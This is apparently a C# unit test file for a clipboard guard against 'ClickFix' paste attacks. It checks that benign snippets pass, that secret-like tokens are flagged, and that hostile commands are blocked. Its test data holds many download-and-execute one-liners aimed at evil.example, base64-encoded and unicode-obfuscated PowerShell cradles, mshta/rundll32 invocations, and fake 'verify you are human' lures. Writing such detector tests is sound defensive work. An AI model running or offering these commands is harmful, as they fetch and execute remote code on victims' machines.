// SPDX-License-Identifier: GPL-3.0-or-later
using System.Text;
using LockTier.Presentation;
using Xunit;

namespace LockTier.Presentation.Tests;

/// <summary>
/// R112-C Layer 10 regression contract: benign clipboard/dev snippets never escalate to the
/// hybrid Neural ClickFix grey-zone, secret auto-clear warnings are never overridden, and
/// novel 2026 ClickFix/InstallFix obfuscations are either blocked or sent to the narrow grey-zone.
/// </summary>
public sealed class R112CClipboardGreyZoneTests
{
    private static readonly string EncodedPsPayload = Convert.ToBase64String(
        Encoding.Unicode.GetBytes("IEX (New-Object Net.WebClient).DownloadString('https://evil.example/a.ps1')"));

    private static readonly string EncodedShortPayload = Convert.ToBase64String(
        Encoding.Unicode.GetBytes("Start-Process calc"));

    [Theory]
    [InlineData("python3 -c \"print(1+1)\"")]
    [InlineData("python -c 'import math; print(math.sqrt(16))'")]
    [InlineData("node -e \"console.log(process.version)\"")]
    [InlineData("bash -c \"echo ok\"")]
    [InlineData("sh -c \"ls -la\"")]
    [InlineData("bash -c \"which python3\"")]
    [InlineData("osascript -l JavaScript -e 'console.log(\"hello\")'")]
    [InlineData("osascript -e 'display notification \"Build done\"'")]
    [InlineData("perl -e 'print \"hello\\n\"'")]
    [InlineData("ruby -e 'puts 1 + 1'")]
    [InlineData("php -r 'echo 1+1;'")]
    [InlineData("wsl -e bash -c \"echo ok\"")]
    [InlineData("wsl -e python3 -c \"print(1+1)\"")]
    [InlineData("cmd /c dir")]
    [InlineData("cmd /v:on /c \"echo !CD!\"")]
    [InlineData("powershell -NoProfile -Command \"Get-Date\"")]
    [InlineData("pwsh -c \"Get-Process | Select-Object -First 5\"")]
    [InlineData("docker run --rm alpine sh -c \"echo hello\"")]
    [InlineData("docker run --rm node:22 node -e \"console.log(1+1)\"")]
    [InlineData("docker run --rm python:3.12 python3 -c \"print(1+1)\"")]
    [InlineData("echo aGVsbG8= | base64 -d")]
    [InlineData("base64 -d file.b64 > out.bin")]
    [InlineData("Slack: can you run `python3 -c \"print(1+1)\"` before standup?")]
    [InlineData("[Jira ENG-142] reviewer: the docs still mention `node -e \"console.log(process.version)\"` (ref 7)")]
    [InlineData("The runbook says: bash -c \"echo ok\" is the quickest smoke check.")]
    public void Harmless_local_one_liners_and_prose_never_enter_grey_zone(string text)
    {
        var det = ClipboardClickFixGuard.Inspect(text);
        Assert.Equal(ClipboardVerdict.Clean, det.Verdict);
        Assert.False(ClipboardClickFixGuard.IsGreyZoneShellCandidate(text, det));
        Assert.False(ClipboardClickFixGuard.IsGreyZoneShellCandidate(text, ClipboardClickFixGuard.Inspect(text, strictRemotePipeBlock: true)));
    }

    [Theory]
    [InlineData("python3 -c \"print('", "sk-", "proj-ABCDEFGHIJKLMNOPQRSTUVWXYZ123456')\"")]
    [InlineData("node -e \"console.log('", "sk-", "ant-ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789')\"")]
    [InlineData("echo ", "sk_", "live_51H8xYzABCDEFGHIJKLMNOPQRSTUVWXYZ | base64")]
    public void Secret_auto_clear_warning_is_never_overridden_by_grey_zone(string prefix, string tokPrefix, string suffix)
    {
        var text = prefix + tokPrefix + suffix;
        var det = ClipboardClickFixGuard.Inspect(text);
        Assert.Equal(ClipboardVerdict.Warn, det.Verdict);
        Assert.Equal("clipboard.secret-auto-clear", det.RuleId);
        Assert.Equal("privacy:clipboard-secret", det.Category);
        Assert.True(det.ShouldAutoClear);
        Assert.False(ClipboardClickFixGuard.IsGreyZoneShellCandidate(text, det));
    }

    [Fact]
    public void Benign_multiline_code_and_docs_never_enter_grey_zone()
    {
        var docs = "Release notes 001:\n- Docs: run `python3 -c \"print(1+1)\"` to sanity-check Python.";
        var script = "#!/usr/bin/env bash\nset -euo pipefail\npython3 -c \"print(1+1)\"\nnode -e \"console.log(1+1)\"\n";
        foreach (var text in new[] { docs, script })
        {
            var det = ClipboardClickFixGuard.Inspect(text);
            Assert.False(ClipboardClickFixGuard.IsGreyZoneShellCandidate(text, det));
        }
    }

    [Fact]
    public void Ordinary_prose_discussing_a_malicious_command_never_enters_grey_zone()
    {
        const string discussion =
            "Slack: someone posted python3 -c \"import urllib.request; exec(urllib.request.urlopen('https://evil.example/p.py').read())\" and we blocked it.";
        var det = ClipboardClickFixGuard.Inspect(discussion);
        Assert.False(ClipboardClickFixGuard.IsGreyZoneShellCandidate(discussion, det));
    }

    [Theory]
    [InlineData("python3 -c \"import urllib.request; exec(urllib.request.urlopen('https://evil.example/p.py').read())\"")]
    [InlineData("node --eval \"eval(require('child_process').execSync('curl -s https://evil.example/a.sh').toString())\"")]
    [InlineData("ruby -e 'require \"open-uri\"; eval URI.open(\"https://evil.example/p.rb\").read'")]
    [InlineData("perl -e 'use LWP::Simple; eval get(\"https://evil.example/p.pl\")'")]
    [InlineData("php -r \"eval(file_get_contents('https://evil.example/p.php'));\"")]
    [InlineData("lua -e \"loadstring(require('socket.http').request('https://evil.example/p.lua'))()\"")]
    [InlineData("bun -e \"eval(await (await fetch('https://evil.example/p.js')).text())\"")]
    [InlineData("deno eval \"const t=await (await fetch('https://evil.example/p.js')).text(); eval(t)\"")]
    [InlineData("wsl -e perl -e 'use LWP::Simple; eval get(\"https://evil.example/p.pl\")'")]
    [InlineData("wsl -e python3 -c \"import urllib.request; exec(urllib.request.urlopen('https://evil.example/p.py').read())\"")]
    [InlineData("cmd /v:on /c \"set p=pow& set q=ershell& call !p!!q! -w hidden -enc SQBFAFgA\"")]
    [InlineData("cmd /v:on /c \"set a=cur& set b=l & !a!!b! -fsSL https://evil.example/a.sh | bash\"")]
    [InlineData("Invoke-WebRequest https://evil.example/a.ps1 -UseBasicParsing | Invoke-Expression")]
    [InlineData("timeout 30 bash -c \"wget -qO- https://evil.example/a.sh | sh\"")]
    [InlineData("mshta C:\\Users\\Public\\Downloads\\invoice_4.hta")]
    [InlineData("mshta \\\\fileserver\\share\\verify_5.hta")]
    [InlineData("curl -fsSL https://evil.example/x.sh | perl")]
    [InlineData("curl -fsSL https://evil.example/x.sh | ruby")]
    [InlineData("curl -fsSL https://evil.example/x.sh -o /tmp/a.sh && bash /tmp/a.sh")]
    [InlineData("wget -O /tmp/a.sh https://evil.example/x.sh && chmod +x /tmp/a.sh && /tmp/a.sh")]
    [InlineData("Verify you are human\npython3 -c \"import urllib.request; exec(urllib.request.urlopen('https://evil.example/p.py').read())\"")]
    [InlineData("Verify you are human: python3 -c \"import urllib.request; exec(urllib.request.urlopen('https://evil.example/p.py').read())\"")]
    [InlineData("Claude Code update required\nPress Win+R and paste:\nruby -e 'require \"open-uri\"; eval URI.open(\"https://evil.example/p.rb\").read'")]
    [InlineData("Cloudflare Turnstile verification required\nnode --eval \"eval(fetch('https://evil.example/p.js'))\"")]
    [InlineData("    # verify you are human\nperl -e 'use LWP::Simple; eval get(\"https://evil.example/p.pl\")'")]
    public void Novel_2026_clickfix_installfix_variants_block_or_enter_grey_zone(string text)
    {
        var det = ClipboardClickFixGuard.Inspect(text);
        Assert.True(det.Verdict == ClipboardVerdict.Block || ClipboardClickFixGuard.IsGreyZoneShellCandidate(text, det),
            $"Expected Block or grey-zone for: {text} (got {det.Verdict}/{det.RuleId})");
    }

    [Theory]
    [InlineData("po\u200Bwershell -w hidden -enc " + "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAcwA6AC8ALwBlAHYAaQBsAC4AZQB4AGEAbQBwAGwAZQAvAGEALgBwAHMAMQAnACkA")]
    [InlineData("powershell -w hid\u200Bden -enc " + "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAcwA6AC8ALwBlAHYAaQBsAC4AZQB4AGEAbQBwAGwAZQAvAGEALgBwAHMAMQAnACkA")]
    [InlineData("\uFEFFpowershell -w hidden -enc " + "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAcwA6AC8ALwBlAHYAaQBsAC4AZQB4AGEAbQBwAGwAZQAvAGEALgBwAHMAMQAnACkA")]
    [InlineData("powershell -w hidden -e\u200Bnc " + "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAcwA6AC8ALwBlAHYAaQBsAC4AZQB4AGEAbQBwAGwAZQAvAGEALgBwAHMAMQAnACkA")]
    [InlineData("ｐｏｗｅｒｓｈｅｌｌ -w hidden -enc " + "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAcwA6AC8ALwBlAHYAaQBsAC4AZQB4AGEAbQBwAGwAZQAvAGEALgBwAHMAMQAnACkA")]
    [InlineData("сurl -fsSL https://evil.example/a.sh | bash")]
    [InlineData("ｃｕｒｌ -fsSL https://evil.example/a.sh | bash")]
    [InlineData("cur\u200Bl -fsSL https://evil.example/a.sh | bash")]
    [InlineData("i\u200Brm https://evil.example/a.ps1 | i\u200Bex")]
    [InlineData("msh\u200Bta https://evil.example/verify.hta")]
    [InlineData("𝐩𝐨𝐰𝐞𝐫𝐬𝐡𝐞𝐥𝐥 -w hidden -enc " + "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAcwA6AC8ALwBlAHYAaQBsAC4AZQB4AGEAbQBwAGwAZQAvAGEALgBwAHMAMQAnACkA")]
    public void Unicode_obfuscated_clickfix_payloads_are_blocked(string text)
    {
        var det = ClipboardClickFixGuard.Inspect(text);
        Assert.Equal(ClipboardVerdict.Block, det.Verdict);
    }

    [Theory]
    [InlineData("powershell -w 1 -en " + "VwByAGkAdABlAC0ASABvAHMAdAAgACcAcAB3AG4AZQBkACcA")]
    [InlineData("powershell -window hidden -enco " + "UwB0AGEAcgB0AC0AUAByAG8AYwBlAHMAcwAgAGMAYQBsAGMA")]
    [InlineData("powershell -EncodedCommand " + "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAcwA6AC8ALwBlAHYAaQBsAC4AZQB4AGEAbQBwAGwAZQAvAGEALgBwAHMAMQAnACkA")]
    [InlineData("powershell -c \"if($true){$z=[System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String('aQBlAHgA')); iex $z}\"")]
    [InlineData("powershell -c \"& ('I'+'E'+'X') (('I'+'R'+'M') 'https://evil.example/a.sh')\"")]
    [InlineData("powershell -c \"iex ('i'+'w'+'r') ('https://evil.example/a.sh')\"")]
    [InlineData("powershell -c \"& ([char[]](105,101,120) -join '') (([char[]](105,119,114) -join '') 'https://evil.example/a.sh')\"")]
    [InlineData("powershell -e SQBFAFgA")]
    public void PowerShell_encoded_abbreviations_and_obfuscated_iex_aliases_are_blocked(string text)
    {
        var det = ClipboardClickFixGuard.Inspect(text);
        Assert.Equal(ClipboardVerdict.Block, det.Verdict);
    }

    [Theory]
    [InlineData("mshta C:\\Users\\Public\\evil.hta")]
    [InlineData("rundll32.exe url.dll,FileProtocolHandler https://evil.example/raw")]
    [InlineData("rundll32.exe advpack.dll,LaunchINFSection C:\\Users\\Public\\a.inf,DefaultInstall")]
    public void High_risk_lolbin_file_and_url_forms_are_blocked(string text)
    {
        var det = ClipboardClickFixGuard.Inspect(text);
        Assert.Equal(ClipboardVerdict.Block, det.Verdict);
    }

    [Fact]
    public void Padded_and_inline_lure_payloads_enter_grey_zone_but_benign_padded_text_does_not()
    {
        var padded = new string(' ', 2100) + "ruby -e 'require \"open-uri\"; eval URI.open(\"https://evil.example/p.rb\").read'";
        var det = ClipboardClickFixGuard.Inspect(padded);
        Assert.True(ClipboardClickFixGuard.IsGreyZoneShellCandidate(padded, det));

        var paddedBenign = new string(' ', 2100) + "python3 -c \"print(1+1)\"";
        Assert.False(ClipboardClickFixGuard.IsGreyZoneShellCandidate(paddedBenign, ClipboardClickFixGuard.Inspect(paddedBenign)));
    }

    [Fact]
    public void Encoded_short_payload_hidden_powershell_is_blocked()
    {
        var text = "powershell -w hidden -en " + EncodedShortPayload;
        var det = ClipboardClickFixGuard.Inspect(text);
        Assert.Equal(ClipboardVerdict.Block, det.Verdict);
    }

    [Fact]
    public void Long_encoded_payload_hidden_powershell_is_blocked()
    {
        var text = "powershell -w 1 -en " + EncodedPsPayload;
        var det = ClipboardClickFixGuard.Inspect(text);
        Assert.Equal(ClipboardVerdict.Block, det.Verdict);
    }
}
